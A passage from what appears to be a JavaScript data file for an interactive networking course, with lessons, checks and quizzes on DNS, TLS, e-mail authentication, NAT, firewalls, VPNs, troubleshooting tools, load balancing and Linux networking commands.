<li><strong>DNSSEC</strong> adds signatures: each zone signs its records, and parents vouch for children's keys (DS records), forming a chain of trust up to the root. It provides <em>integrity</em>, not privacy.</li>
<li><strong>DoT</strong> (DNS over TLS, port 853) and <strong>DoH</strong> (DNS over HTTPS, port 443) encrypt the query between you and the resolver — <em>privacy</em> on the local network.</li>
</ul>`)}
${e("How CDNs use DNS to send you to the nearest server",`
<p>When you resolve a name served by a CDN, the authoritative server looks at the resolver's location (or the <strong>EDNS Client Subnet</strong> hint) and answers with the IP of a nearby edge server. A CNAME often points from <code>www.shop.com</code> to something like <code>shop.cdn-provider.net</code> so the CDN controls the answer. Combined with short TTLs this lets traffic be steered away from overloaded or failed sites in seconds.</p>`)}
`,checks:[{after:"why-dns",q:"What does DNS mainly do?",a:["Encrypt websites","Translate names into IP addresses","Assign IP addresses"],c:1,why:"People remember names, routers need addresses. (Assigning addresses is DHCP.)"},{after:"hierarchy",q:"In en.wikipedia.org, which part is the top-level domain?",a:["en","wikipedia","org"],c:2,why:"Names are read right to left: root, then .org, then wikipedia, then en."},{after:"resolution",q:"Who walks the tree root → TLD → authoritative for you?",a:["The recursive resolver","Your browser","The web server"],c:0,why:"Your device asks one resolver (e.g. 1.1.1.1), which does the legwork and caches it."},{after:"records",q:"Which record says where e-mail for a domain goes?",a:["A","MX","CNAME"],c:1,why:"MX = mail exchanger."}],quiz:[{q:"Which record maps a name to an IPv6 address?",a:["A","AAAA","MX","PTR"],c:1,why:'AAAA ("quad-A") records hold 128-bit IPv6 addresses.'},{q:"Who does a recursive resolver ask first on a cold cache?",a:["The authoritative server","A root server","The TLD server","Your browser"],c:1,why:"Root servers point it to the right TLD servers, which point to the authoritative ones."},{q:"What does the TTL on a DNS record control?",a:["How many hops the reply may take","How long it may be cached","Its priority","Its encryption"],c:1,why:"The record TTL is the number of seconds resolvers may cache the answer."}]},{id:"http-tls",level:"apps",icon:"🔐",color:"#4cc9ff",minutes:12,title:"HTTP & TLS",summary:"What happens when you load a page: requests, responses, and encryption.",body:`
<h2 id="http">HTTP: requests and responses</h2>
<p><strong>HTTP</strong> is the language of the web. A client sends a <strong>request</strong> (method, path, headers, optional body); the server returns a <strong>response</strong> (status code, headers, body). It's plain text in HTTP/1.1, so you can read it. Build a request below and see what the server sends back.</p>
<div data-widget="http"></div>
<h3>Status codes at a glance</h3>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Range</th><th>Meaning</th><th>Classics</th></tr>
<tr><td>1xx</td><td>Informational</td><td>101 Switching Protocols</td></tr>
<tr><td>2xx</td><td>Success</td><td>200 OK, 201 Created, 204 No Content</td></tr>
<tr><td>3xx</td><td>Redirection</td><td>301 Moved Permanently, 304 Not Modified</td></tr>
<tr><td>4xx</td><td>Client error</td><td>400, 401 Unauthorized, 403 Forbidden, 404 Not Found, 429 Too Many Requests</td></tr>
<tr><td>5xx</td><td>Server error</td><td>500, 502 Bad Gateway, 503 Unavailable</td></tr>
</table></div>

<h2 id="page-load">Everything that happens when you hit Enter</h2>
<ol>
<li><strong>DNS</strong> resolves the hostname to an IP.</li>
<li><strong>TCP</strong> handshake to port 443 (or a QUIC handshake over UDP).</li>
<li><strong>TLS</strong> handshake: agree on keys, verify the server's certificate.</li>
<li><strong>HTTP</strong> request for the page; the response HTML references CSS, JS, images…</li>
<li>The browser reuses the connection (HTTP/2 multiplexing) to fetch the rest, then renders.</li>
</ol>

<h2 id="tls">TLS: the S in HTTPS</h2>
<p><strong>TLS</strong> gives three guarantees: <strong>confidentiality</strong> (nobody can read it), <strong>integrity</strong> (nobody can modify it unnoticed) and <strong>authentication</strong> (you're talking to the real server). Step through a TLS 1.3 handshake:</p>
<div data-widget="tls"></div>
${t('Diffie‑Hellman is like mixing paint: you and I each keep a secret colour, publicly exchange "common yellow + my secret" mixtures, then each add our own secret to the other’s mixture. We end up with the same final colour, but an eavesdropper who saw only the mixtures can’t un‑mix them.')}

${e("Certificates and the chain of trust",`
<p>A certificate binds a public key to a domain name, signed by a <strong>Certificate Authority</strong>. Your browser ships with ~150 trusted root CAs. A server sends its <em>leaf</em> certificate plus <em>intermediates</em>; the browser verifies each signature up to a trusted root, checks the name matches, and that nothing has expired or been revoked.</p>
<pre class="code">ISRG Root X1           <span class="c"># root, in your OS/browser trust store</span>
 └─ R11                <span class="c"># intermediate CA</span>
     └─ example.org    <span class="c"># leaf: public key + names + validity</span></pre>
<p><strong>Certificate Transparency</strong> logs make every issued certificate public, so mis‑issuance gets noticed. Let's Encrypt made certificates free and automated (ACME), which is a big reason most web traffic is now encrypted.</p>`)}
${e("HTTP/1.1 vs HTTP/2 vs HTTP/3",`
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>HTTP/1.1</th><th>HTTP/2</th><th>HTTP/3</th></tr>
<tr><td>Format</td><td>Text</td><td>Binary frames</td><td>Binary frames</td></tr>
<tr><td>Transport</td><td>TCP</td><td>TCP</td><td>QUIC (UDP)</td></tr>
<tr><td>Parallel requests</td><td>~6 connections per host</td><td>Many streams on one connection</td><td>Independent streams, no TCP HOL blocking</td></tr>
<tr><td>Header compression</td><td>No</td><td>HPACK</td><td>QPACK</td></tr>
</table></div>`)}
${e("Forward secrecy: why recorded traffic stays safe",`
<p>In old RSA key exchange the browser encrypted the session key with the server's long‑term key. Steal that key years later and you could decrypt every recorded session. TLS 1.3 <em>requires</em> <strong>ephemeral Diffie‑Hellman</strong> (ECDHE): fresh keys per connection, thrown away afterwards. Compromising the server's certificate key later reveals nothing about past sessions — that's <strong>forward secrecy</strong>.</p>`)}
`,checks:[{after:"http",q:"Which status code range means the server failed?",a:["2xx","4xx","5xx"],c:2,why:"4xx = the client asked for something wrong, 5xx = the server broke."},{after:"page-load",q:"What happens first when you open a website?",a:["DNS lookup","TLS handshake","HTTP request"],c:0,why:"Before anything can connect, the name has to become an IP address."},{after:"tls",q:"In the paint-mixing picture of Diffie-Hellman, what does the eavesdropper see?",a:["Both secret colours","Only the mixtures, which can’t be un-mixed","The final colour"],c:1,why:"Both sides reach the same key without ever sending it."}],quiz:[{q:"What does HTTP 404 mean?",a:["Server crashed","Not Found","Forbidden","Moved permanently"],c:1,why:"4xx are client errors; 404 means the resource doesn’t exist on the server."},{q:"Which TLS property ensures you talk to the real server?",a:["Confidentiality","Integrity","Authentication","Compression"],c:2,why:"The certificate chain authenticates the server’s identity."},{q:"What does HTTP/3 run on?",a:["TCP","QUIC over UDP","SCTP","Raw IP"],c:1,why:"HTTP/3 maps HTTP semantics onto QUIC, which runs over UDP."}]},{id:"email",level:"apps",icon:"✉️",color:"#ffd166",minutes:11,title:"E-mail: SMTP, SPF, DKIM, DMARC",summary:"How a mail finds its way, and why spam protection lives in DNS.",body:`
<h2 id="flow">The journey of an e-mail</h2>
<p>E-mail is one of the oldest Internet services, and it still works like the post:</p>
<ol>
<li>Your mail app (the <strong>MUA</strong>) submits the message to your provider’s server over <strong>SMTP</strong> on port <strong>587</strong>, after you log in.</li>
<li>Your provider’s server looks up the recipient domain’s <strong>MX record</strong> in DNS, which says which server accepts mail for it.</li>
<li>It connects to that server on port <strong>25</strong> and hands the message over with SMTP.</li>
<li>The recipient reads it later with <strong>IMAP</strong> (port 993) or in a web app.</li>
</ol>
${t("SMTP is a courier who accepts any envelope and never checks the sender’s name on it. SPF, DKIM and DMARC are the security desk at the receiving building, checking whether the courier and the letter are really from who they claim.")}

<h2 id="smtp">Talking SMTP</h2>
<p>SMTP is a text protocol you could type by hand:</p>
<pre class="code"><span class="s">S: 220 mx1.mail.example ESMTP</span>
C: EHLO smtp.lovelace.org
<span class="s">S: 250-STARTTLS</span>
C: MAIL FROM:&lt;ada@lovelace.org&gt;
C: RCPT TO:&lt;grace@mail.example&gt;
C: DATA
C: From: Ada &lt;ada@lovelace.org&gt;
C: Subject: Engines
C: .
<span class="s">S: 250 OK queued</span></pre>
${o("Nothing in SMTP verifies <code>MAIL FROM</code> or the <code>From:</code> header. Anyone can claim to be <code>ceo@bank.example</code>. That gap is why phishing works, and why the following three checks exist.")}

<h2 id="auth">SPF, DKIM, DMARC</h2>
<ul>
<li><strong>SPF</strong>: the domain publishes in DNS which IPs may send its mail: <code>v=spf1 ip4:198.51.100.0/24 -all</code>.</li>
<li><strong>DKIM</strong>: the sending server <em>signs</em> headers and body; the public key sits in DNS under <code>selector._domainkey.domain</code>.</li>
<li><strong>DMARC</strong>: the domain’s policy (<code>p=none / quarantine / reject</code>). It requires SPF or DKIM to pass <em>and</em> match the visible <code>From:</code> domain, and asks for reports.</li>
</ul>
<p>Send three mails and watch the checks:</p>
<div data-widget="email"></div>

${e("Why forwarding breaks SPF but not DKIM",`
<p>When a mailing list or forwarder re-sends your mail, it comes from <em>their</em> IP, which isn’t in your SPF record, so SPF fails. The DKIM signature, however, travels <em>with</em> the message and stays valid as long as the signed headers and body aren’t changed. Mailing lists that add a footer break DKIM too; <strong>ARC</strong> (Authenticated Received Chain) lets intermediaries vouch for the original results.</p>`)}
${e("Transport encryption: STARTTLS and MTA-STS",`
<p>Server-to-server SMTP upgrades to TLS with <code>STARTTLS</code>, but that is <em>opportunistic</em>: an attacker in the middle can strip the STARTTLS offer and force plain text. <strong>MTA-STS</strong> lets a domain publish “always use TLS with a valid certificate for my MX”, and <strong>TLS-RPT</strong> reports failures. End-to-end encryption (S/MIME, PGP) is a separate layer that protects the content even from the mail servers.</p>`)}
`,checks:[{after:"flow",q:"On which port does your mail app submit mail to your provider?",a:["25","587","993"],c:1,why:"587 is submission (after login); 25 is server to server, 993 is IMAP for reading."},{after:"smtp",q:"What does SMTP itself check about the sender’s address?",a:["Nothing","The password","The DKIM signature"],c:0,why:"Anyone can claim any sender. That gap is why SPF, DKIM and DMARC exist."},{after:"auth",q:"Where does the receiving server find the DKIM public key?",a:["In the e-mail itself","In the sender domain’s DNS","At the recipient’s ISP"],c:1,why:"It sits under selector._domainkey.domain, so anyone can verify the signature."}],quiz:[{q:"Which DNS record tells servers where to deliver mail for a domain?",a:["A","MX","PTR","SOA"],c:1,why:"MX (Mail eXchanger) records list the servers that accept mail for the domain, with priorities."},{q:"What does SPF check?",a:["The message signature","Whether the sending IP is allowed to send for the domain","The spelling of the subject","If the mailbox exists"],c:1,why:"SPF compares the connecting IP with the list published in the domain’s TXT record."},{q:"A forwarded mail fails SPF but passes DKIM (aligned). What does DMARC say?",a:["Reject","Pass","Quarantine","Bounce to sender"],c:1,why:"DMARC passes if either SPF or DKIM passes and aligns with the From: domain."}]},{id:"nat-firewalls",level:"apps",icon:"🛡️",color:"#ff5470",minutes:11,title:"NAT, firewalls & security",summary:"Sharing one public IP, filtering traffic, and defending networks.",body:`
<h2 id="nat">NAT: many devices, one public IP</h2>
<p>Your home has dozens of devices but your ISP gives you <em>one</em> public IPv4. <strong>NAT</strong> (Network Address Translation — strictly, <strong>PAT</strong> / NAPT) on your router rewrites outgoing packets' private source <code>IP:port</code> to its public IP and a unique port, and remembers the mapping so replies can be translated back.</p>
<div data-widget="nat"></div>
${s("A side effect: unsolicited inbound connections have no mapping, so they get dropped. NAT isn’t a security feature by design, but it behaves a bit like a firewall — and it’s why hosting a game server at home needs <strong>port forwarding</strong>.")}

<h2 id="firewalls">Firewalls</h2>
<p>A <strong>firewall</strong> decides which traffic is allowed. Rules match fields like source, destination, protocol and port, and are evaluated <strong>top to bottom — first match wins</strong>. A good policy ends with "deny everything else" (<strong>default deny</strong>). <strong>Stateful</strong> firewalls track connections, so replies to traffic you started are allowed automatically.</p>
<p>Write rules to pass the test traffic below — let the web through, keep the attackers out.</p>
<div data-widget="firewall"></div>

<h2 id="threats">Common threats</h2>
<ul>
<li><strong>Eavesdropping</strong> on unencrypted traffic → use TLS/VPNs.</li>
<li><strong>Spoofing</strong> (fake source IPs, ARP/DNS poisoning) → validation, DNSSEC, DAI.</li>
<li><strong>DDoS</strong> — floods from many machines → scrubbing services, anycast, rate limits.</li>
<li><strong>Port scanning</strong> to find open services → close what you don't need, default deny.</li>
<li><strong>Lateral movement</strong> after one device is compromised → segmentation (VLANs, zero trust).</li>
</ul>

${e("NAT types and NAT traversal (STUN, TURN, ICE)",`
<p>Video calls want direct peer‑to‑peer connections, but both peers are often behind NAT. Using a <strong>STUN</strong> server each peer discovers its public <code>IP:port</code> mapping; peers exchange these candidates (via <strong>ICE</strong>) and try to "punch holes" by sending to each other simultaneously. With strict <em>symmetric</em> NATs (a different mapping per destination) hole punching fails, and traffic is relayed through a <strong>TURN</strong> server instead. This is the machinery under WebRTC.</p>`)}
${e("Zero trust: forget the castle and moat",`
<p>The traditional model trusted everything inside the perimeter firewall. Once an attacker got in (phishing, a vulnerable printer), they could roam freely. <strong>Zero trust</strong> assumes the network is hostile: every request is authenticated and authorised based on user identity, device health and context, regardless of where it comes from. Micro‑segmentation limits what any one machine can reach, and VPN‑less access proxies replace "being on the network" as a credential.</p>`)}
${e("VPNs: tunnels with encryption",`
<p>A VPN encapsulates your packets inside encrypted packets to a VPN server. <strong>IPsec</strong> works at layer 3 and is common site‑to‑site. <strong>WireGuard</strong> is a modern, minimal design (~4 000 lines) using Curve25519, ChaCha20‑Poly1305 and UDP. To the local network, all traffic looks like one encrypted UDP flow to the VPN server.</p>`)}
`,checks:[{after:"nat",q:"Why are unsolicited inbound connections dropped behind NAT?",a:["NAT encrypts them","There’s no mapping saying which device they’re for","The ISP blocks them"],c:1,why:"Only traffic you started creates a mapping; that’s why servers at home need port forwarding."},{after:"firewalls",q:"What should a good firewall rule list end with?",a:["Deny everything else","Allow everything else","Nothing"],c:0,why:"Default deny: anything you didn’t explicitly allow is blocked."},{after:"threats",q:"What limits lateral movement after one device is hacked?",a:["A faster router","Port scanning","Segmentation (VLANs, zero trust)"],c:2,why:"If the camera VLAN can’t reach the servers, a hacked camera stays a small problem."}],quiz:[{q:"What does PAT/NAPT change in outgoing packets?",a:["Only destination IP","Source IP and source port","The TTL","The MAC address only"],c:1,why:"It rewrites the private source IP:port to the public IP and a unique port, then tracks the mapping."},{q:"Firewall rules are usually evaluated…",a:["Randomly","Bottom to top","Top to bottom, first match wins","All at once, majority wins"],c:2,why:"Order matters: the first matching rule decides, which is why default-deny goes last."},{q:"Which technique relays WebRTC media when hole punching fails?",a:["STUN","TURN","DHCP","ARP"],c:1,why:"TURN servers relay the traffic when direct peer-to-peer paths can’t be established."}]},{id:"vpn",level:"apps",icon:"🔐",color:"#8b7bff",minutes:10,title:"VPNs & WireGuard",summary:"Tunnels, what a VPN really hides, and how modern VPNs like WireGuard work.",body:`
<h2 id="tunnel">A tunnel is a packet inside a packet</h2>
<p>A <strong>VPN</strong> (virtual private network) takes your whole IP packet, encrypts it, and puts it as the <em>payload</em> of a new packet addressed to a VPN server. Networks in between only see the outer packet: encrypted UDP to one server. The server unwraps it and forwards the inner packet as if you were sitting there.</p>
${t("Instead of posting a postcard, you put it in a locked box and mail the box to a friend abroad, who opens it and posts the postcard from there. The local post office only knows you sent a box to your friend.")}

<h2 id="sees">Who can see what?</h2>
<p>Toggle the VPN and HTTPS and look at what each observer learns:</p>
<div data-widget="vpn"></div>
${s("A VPN moves trust; it doesn’t remove it. Your café and ISP learn less, but the VPN provider now sees everything they used to see. HTTPS still matters inside the tunnel.")}

<h2 id="uses">Two kinds of VPN</h2>
<ul>
<li><strong>Remote access</strong>: your laptop or phone connects into the company network, or out through a privacy VPN provider.</li>
<li><strong>Site-to-site</strong>: two office routers keep a permanent tunnel, so both LANs behave like one network across the Internet.</li>
</ul>

<h2 id="wireguard">WireGuard</h2>
<p><strong>WireGuard</strong> is a modern VPN built into Linux, about 4 000 lines of code versus hundreds of thousands for older stacks. Each peer has a key pair; the config lists peers, their public keys and which IPs (<code>AllowedIPs</code>) live behind them. It uses one fixed set of modern crypto (Curve25519, ChaCha20-Poly1305, BLAKE2s) and runs over UDP, by default on port 51820.</p>
<pre class="code"><span class="c"># /etc/wireguard/wg0.conf on a laptop</span>
[Interface]
PrivateKey = <span class="s">(laptop private key)</span>
Address    = 10.8.0.2/32

[Peer]
PublicKey  = <span class="s">(server public key)</span>
Endpoint   = vpn.example:51820
AllowedIPs = <span class="n">0.0.0.0/0, ::/0</span>   <span class="c"># send everything through the tunnel</span></pre>

${e("IPsec vs OpenVPN vs WireGuard",`
<div class="tbl-wrap"><table class="tbl">
<tr><th></th><th>IPsec</th><th>OpenVPN</th><th>WireGuard</th></tr>
<tr><td>Layer</td><td>3 (in the kernel)</td><td>user space over TLS</td><td>3 (in the kernel)</td></tr>
<tr><td>Transport</td><td>ESP (IP proto 50), UDP 500/4500</td><td>UDP or TCP</td><td>UDP</td></tr>
<tr><td>Config</td><td>complex, many cipher choices</td><td>certificates, many options</td><td>keys + AllowedIPs, no choices</td></tr>
<tr><td>Typical use</td><td>site-to-site, enterprise</td><td>remote access, legacy</td><td>everything new</td></tr>
</table></div>`)}
${e("Split tunnelling, MTU and DNS leaks",`
<ul>
<li><strong>Split tunnel</strong>: only company subnets go through the VPN (<code>AllowedIPs = 10.0.0.0/8</code>), the rest goes direct. <strong>Full tunnel</strong>: <code>0.0.0.0/0</code>.</li>
<li><strong>MTU</strong>: the extra outer headers (WireGuard adds about 60–80 bytes) mean inner packets must be smaller. WireGuard defaults to MTU 1420. Get it wrong and big packets vanish.</li>
<li><strong>DNS leak</strong>: if your device still asks the café’s DNS server, everyone sees which sites you look up even though traffic is tunnelled. A good VPN client also routes DNS through the tunnel.</li>
</ul>`)}
`,checks:[{after:"tunnel",q:"What do networks between you and the VPN server see?",a:["Every website you visit","Encrypted packets to one VPN server","Nothing at all"],c:1,why:"The inner packet is encrypted inside the outer one."},{after:"sees",q:"With a VPN on, who can now see what your ISP used to see?",a:["Nobody","The websites","The VPN provider"],c:2,why:"A VPN moves trust; it doesn’t remove it."},{after:"uses",q:"Two offices permanently linked so their LANs act as one: which VPN type?",a:["Site-to-site","Remote access","Privacy VPN"],c:0,why:"The routers keep a permanent tunnel; no single user connects."},{after:"wireguard",q:"In a WireGuard config, what does AllowedIPs say?",a:["Which users may log in","Which addresses live behind a peer","Which websites are blocked"],c:1,why:"It decides which traffic goes to which peer through the tunnel."}],quiz:[{q:"With a full-tunnel VPN on café Wi-Fi, what does the café network see?",a:["Every site you visit","Encrypted traffic to the VPN server","Your passwords","Nothing at all, not even traffic"],c:1,why:"Everything is wrapped in encrypted packets to the VPN server; only that destination is visible."},{q:"Which port and transport does WireGuard use by default?",a:["TCP 443","UDP 51820","UDP 500","TCP 1194"],c:1,why:"WireGuard runs over UDP, conventionally port 51820."},{q:"Why does a VPN tunnel reduce the usable MTU?",a:["Encryption compresses data","The extra outer headers take space in each packet","VPNs only allow small files","TTL is decreased"],c:1,why:"Outer IP/UDP/WireGuard headers add bytes, so the inner packet must be smaller to fit the link MTU."}]},{id:"troubleshooting",level:"pro",icon:"🩺",color:"#5cf2c2",minutes:15,title:"Troubleshooting like a pro",summary:"ping, traceroute, dig, curl and friends: diagnose any network problem in a real terminal.",body:`
<h2 id="method">A method, not a guess</h2>
<p>When "the Internet is down", pros don’t reboot things at random. They walk the stack <strong>bottom‑up</strong> and ask one question per layer. The first layer that fails is where the problem is.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Question</th><th>Layer</th><th>Tool</th></tr>
<tr><td>Am I connected, and do I have an IP address?</td><td>1–3</td><td><code>ip addr</code> / <code>ipconfig</code></td></tr>
<tr><td>Can I reach my gateway?</td><td>2–3</td><td><code>ping 192.168.1.1</code>, <code>arp -a</code></td></tr>
<tr><td>Can I reach the Internet by IP?</td><td>3</td><td><code>ping 1.1.1.1</code>, <code>traceroute</code></td></tr>
<tr><td>Do names resolve?</td><td>7 (DNS)</td><td><code>dig</code>, <code>nslookup</code></td></tr>
<tr><td>Is the service answering?</td><td>4–7</td><td><code>nc -zv host 443</code>, <code>curl -I</code></td></tr>
</table></div>
${t('A doctor checks pulse, then breathing, then the specific symptom. "Can ping 1.1.1.1 but not google.com" is a symptom that points straight at DNS.')}

<h2 id="terminal">Your terminal</h2>
<p>This is a simulated Linux laptop on a home network. Try the missions on the right; type <code>help</code> for every command. Use <kbd>↑</kbd> for history and <kbd>Tab</kbd> to autocomplete.</p>
<div data-widget="terminal"></div>

<h2 id="reading">Reading the output</h2>
<ul>
<li><strong>ping</strong>: <code>time=</code> is the round‑trip time and <code>ttl=</code> is the remaining TTL. A starting value of 64 (Linux/macOS) or 128 (Windows) minus the hops tells you roughly how far away the host is.</li>
<li><strong>traceroute</strong>: <code>* * *</code> doesn’t always mean broken; many routers simply don’t answer probes. Worry only if the destination itself doesn’t answer.</li>
<li><strong>dig</strong>: check <code>status: NOERROR</code> vs <code>NXDOMAIN</code> (the name doesn’t exist) vs <code>SERVFAIL</code> (the resolver couldn’t get an answer).</li>
<li><strong>curl -I</strong>: shows HTTP status and headers without downloading the page body.</li>
</ul>

${e("Packet capture: tcpdump and Wireshark",`
<p>When the tools above aren’t enough, look at the packets themselves. <code>tcpdump</code> captures from the command line:</p>
<pre class="code"><span class="k">$</span> sudo tcpdump -i eth0 -n 'tcp port 443 and host 93.184.215.14'
<span class="c">12:00:01.000 IP 192.168.1.42.51514 > 93.184.215.14.443: Flags [S], seq 1</span>
<span class="c">12:00:01.018 IP 93.184.215.14.443 > 192.168.1.42.51514: Flags [S.], seq 9, ack 2</span>
<span class="c">12:00:01.018 IP 192.168.1.42.51514 > 93.184.215.14.443: Flags [.], ack 10</span></pre>
<p>There’s the three‑way handshake: <code>[S]</code> SYN, <code>[S.]</code> SYN‑ACK, <code>[.]</code> ACK. <strong>Wireshark</strong> opens the same captures in a GUI and decodes hundreds of protocols layer by layer. It’s the single best tool for learning networking.</p>`)}
${e("MTU problems: when small pages load but big ones hang",`
<p>A classic mystery: SSH logins work, small pages load, but big downloads stall. Often a tunnel (VPN, PPPoE) lowers the path <strong>MTU</strong>, and a firewall blocks the ICMP "Fragmentation Needed" messages that <strong>Path MTU Discovery</strong> relies on. Big packets vanish silently, creating a "black hole". Test it with <code>ping -M do -s 1472 host</code> (1472 + 28 bytes of headers = 1500). The fix is to allow ICMP or clamp the TCP MSS on the router.</p>`)}
`,checks:[{after:"method",q:"How do pros find a network fault?",a:["Walk the layers bottom-up; the first failing layer is the problem","Reboot everything","Start with the browser"],c:0,why:"Link, gateway, Internet by IP, DNS, service: one question per layer."},{after:"reading",q:"traceroute shows * * * for one hop but the destination answers. Is something broken?",a:["Yes, that router is down","Probably not: many routers ignore probes","Yes, DNS is broken"],c:1,why:"Only worry if the destination itself doesn’t answer."}],quiz:[{q:"You can ping 1.1.1.1 but not example.com. What is most likely broken?",a:["The cable","DNS","TCP","The default gateway"],c:1,why:"Reaching an IP proves routing works; failing on a name points at name resolution."},{q:"A Linux host replies with ttl=57. About how many hops away is it?",a:["57","7","64","121"],c:1,why:"Linux starts at 64; 64 − 57 = 7 routers decremented it."},{q:"What does dig status NXDOMAIN mean?",a:["Server crashed","The domain name does not exist","Timeout","The answer is cached"],c:1,why:"NXDOMAIN = Non-eXistent DOMAIN, an authoritative “no such name”."}]},{id:"scale",level:"pro",icon:"⚖️",color:"#ffd166",minutes:12,title:"Load balancing, CDNs & scale",summary:"How the biggest sites serve billions: load balancers, health checks, caching and edge networks.",body:`
<h2 id="one-server">One server is never enough</h2>
<p>A single server is a single point of failure, and it has a capacity limit. Big services spread traffic across many identical servers behind a <strong>load balancer</strong> (LB). Clients connect to one address (a <em>virtual IP</em>), and the LB picks a healthy backend for each connection or request.</p>
${t("A load balancer is the host at a busy restaurant. Instead of letting every guest crowd the first waiter, they seat each party with whoever is free, and stop seating anyone at a table whose waiter called in sick.")}

<h2 id="algorithms">Balancing algorithms</h2>
<ul>
<li><strong>Round robin</strong>: 1, 2, 3, 1, 2, 3… Simple, but ignores how busy each server is.</li>
<li><strong>Weighted</strong>: bigger servers get proportionally more.</li>
<li><strong>Least connections</strong>: send to whoever has the fewest active requests, which adapts to slow servers.</li>
<li><strong>Hash (IP or cookie)</strong>: the same client always lands on the same server ("sticky sessions").</li>
</ul>
<p>Run the simulator. Then make server B slow and compare round robin to least connections. Kill a server and watch the <strong>health checks</strong> take it out of rotation.</p>
<div data-widget="loadbalancer"></div>

<h2 id="l4-l7">Layer 4 vs layer 7</h2>
<p>An <strong>L4</strong> load balancer only looks at IPs and ports, so it is blazingly fast and protocol‑agnostic. An <strong>L7</strong> load balancer (reverse proxy) understands HTTP. It can route <code>/api</code> to one pool and <code>/images</code> to another, terminate TLS, add headers and retry failed requests. Most websites use both: L4 at the edge, L7 behind it.</p>

<h2 id="cdn">CDNs: bring the content closer</h2>
<p>Latency is bound by the speed of light. A <strong>Content Delivery Network</strong> keeps copies of content on servers in hundreds of cities. With <strong>anycast</strong> or DNS steering, you hit the nearest <em>edge</em>. If it has the file cached (a <em>hit</em>), the answer comes back in a few milliseconds. On a <em>miss</em>, the edge fetches it from the <strong>origin</strong> once and serves everyone after that.</p>
${s("The <code>Cache-Control</code> header tells caches how long a response may be reused. <code>max-age=31536000, immutable</code> on fingerprinted files like <code>app.3f9a.js</code> lets browsers and CDNs keep them for a year.")}

${e("Consistent hashing: adding servers without reshuffling everything",`
<p>With naive hashing (<code>server = hash(key) % N</code>), adding one server changes <code>N</code> and remaps almost every key, so caches go cold everywhere at once. <strong>Consistent hashing</strong> places servers and keys on a ring; each key goes to the next server clockwise. Adding or removing a server only moves the keys in its arc, about 1/N of them. <em>Virtual nodes</em> (many points per server) even out the load. This idea powers CDNs, distributed caches and databases like Cassandra and DynamoDB.</p>`)}
${e("Health checks, failover and the thundering herd",`
<p>LBs probe backends (for example <code>GET /healthz</code> every 2 s) and pull one out after N failures. Careful design matters. If health checks call a shared database and the database slows down, <em>every</em> server fails its check at once and the LB marks the whole fleet dead. When a cache expires, thousands of requests may hit the origin simultaneously (a <strong>thundering herd</strong>). Request coalescing, jittered expiry and "serve stale while revalidating" smooth it out.</p>`)}
${e("Global traffic: DNS, anycast and BGP working together",`
<p>A request to a global service is steered three times: <strong>GeoDNS</strong> or <strong>anycast</strong> picks a region, an L4 LB in that data centre spreads flows across machines with ECMP and consistent hashing, and an L7 proxy routes the HTTP request to the right microservice. If a whole region fails, DNS or BGP announcements shift users elsewhere within seconds to minutes.</p>`)}
`,checks:[{after:"one-server",q:"What do clients connect to in front of a server pool?",a:["Each server’s own IP","One virtual IP of the load balancer","The DNS server"],c:1,why:"The load balancer owns one address and picks a healthy backend."},{after:"algorithms",q:"Which algorithm keeps the same client on the same server?",a:["Round robin","Least connections","Hash (IP or cookie)"],c:2,why:"Hashing the client gives “sticky sessions”."},{after:"l4-l7",q:"What can only a layer-7 load balancer do?",a:["Route by URL path","Forward by port","Forward TCP"],c:0,why:"It understands HTTP, so it can send /api and /images to different pools."},{after:"cdn",q:"Why does a CDN make sites faster?",a:["Copies sit close to users, so the light travels less","It compresses the Internet","It skips DNS"],c:0,why:"Latency is bound by distance; a nearby edge answers in milliseconds."}],quiz:[{q:"One backend becomes much slower. Which algorithm adapts automatically?",a:["Round robin","Least connections","IP hash","Random"],c:1,why:"A slow server accumulates open requests, so least-connections sends it fewer new ones."},{q:"What does a CDN cache “miss” cause?",a:["An error page","The edge fetches from the origin","A DNS lookup","A TCP reset"],c:1,why:"On a miss the edge retrieves the object from the origin, caches it and serves it."},{q:"Which can route /api and /images to different server pools?",a:["An L4 load balancer","An L7 load balancer","A switch","ARP"],c:1,why:"Only an L7 (HTTP-aware) load balancer can read the URL path."}]},{id:"linux-net",level:"pro",icon:"🐧",color:"#ffd166",minutes:14,title:"Linux networking commands",summary:"ip, ss, dig, curl, tcpdump and traceroute: see and control the network from a Linux shell.",body:`
<h2 id="ip">ip: addresses, links and routes</h2>
<p>On Linux the <code>ip</code> command (from <em>iproute2</em>) replaced the old <code>ifconfig</code>, <code>route</code> and <code>arp</code>. Three subcommands cover most days:</p>
<pre class="code"><span class="k">$</span> ip -br addr                 <span class="c"># every interface and its addresses, one line each</span>
<span class="c">lo     UNKNOWN  127.0.0.1/8 ::1/128</span>
<span class="c">eth0   UP       192.168.1.42/24 fe80::a00:27ff:fe4e:66a1/64</span>
<span class="k">$</span> ip route                     <span class="c"># the routing table</span>
<span class="c">default via 192.168.1.1 dev eth0 proto dhcp metric 100</span>
<span class="c">192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.42</span>
<span class="k">$</span> ip route get 1.1.1.1         <span class="c"># which route would this packet take?</span>
<span class="c">1.1.1.1 via 192.168.1.1 dev eth0 src 192.168.1.42</span>
<span class="k">$</span> ip neigh                     <span class="c"># the ARP / neighbour cache</span>
<span class="c">192.168.1.1 dev eth0 lladdr 3c:84:6a:11:22:33 REACHABLE</span></pre>
${t("<code>ip addr</code> is your house number, <code>ip route</code> is the list of signposts at your door, and <code>ip neigh</code> is the notebook of which neighbour lives in which house.")}

<h2 id="ss">ss: who is listening, who is connected</h2>
<p><code>ss</code> (socket statistics) replaced <code>netstat</code>. The flags spell a useful word: <code>-t</code> TCP, <code>-u</code> UDP, <code>-l</code> listening, <code>-n</code> numbers instead of names, <code>-p</code> show the process.</p>
<pre class="code"><span class="k">$</span> sudo ss -tulpn
<span class="c">Netid State  Local Address:Port  Process</span>
<span class="c">udp   UNCONN 127.0.0.53%lo:53    users:(("systemd-resolve",pid=612))</span>
<span class="c">tcp   LISTEN 0.0.0.0:22          users:(("sshd",pid=901))</span>
<span class="c">tcp   LISTEN 127.0.0.1:5432      users:(("postgres",pid=1180))</span></pre>
${s("<code>0.0.0.0:22</code> listens on every interface: reachable from the network. <code>127.0.0.1:5432</code> only accepts connections from the machine itself. This one detail decides whether a database is exposed to the world.")}

<h2 id="terminal">Try it</h2>
<p>The simulated terminal supports the troubleshooting commands. Work through its missions:</p>
<div data-widget="terminal"></div>

